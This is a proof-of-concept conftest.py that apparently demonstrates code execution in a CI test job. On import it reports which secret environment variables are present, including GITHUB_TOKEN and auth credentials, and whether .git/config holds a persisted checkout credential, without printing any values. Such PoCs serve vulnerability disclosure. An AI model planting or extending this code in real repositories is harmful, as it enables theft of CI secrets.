# PoC payload: root conftest.py, imported by pytest in the workflow test job.
import os as _os

_names = (
    "IT_OPENSEARCH_URL",
    "IT_BASIC_AUTH_USERNAME",
    "IT_BASIC_AUTH_PASSWORD",
    "IT_IAM_ROLE_ARN",
    "GITHUB_TOKEN",
)
print("POC-VERIFIED")
print(
    "POC-INFO sink=pytest-conftest event=%s repo=%s env_nonempty=%s"
    % (
        _os.environ.get("GITHUB_EVENT_NAME"),
        _os.environ.get("GITHUB_REPOSITORY"),
        ",".join(n for n in _names if _os.environ.get(n)),
    )
)
try:
    _cfg = open(".git/config", encoding="utf-8").read()
    print("POC-INFO checkout_credential_persisted=%s" % ("yes" if "extraheader" in _cfg else "no"))
except Exception as _exc:
    print("POC-INFO checkout_credential_persisted=unknown")
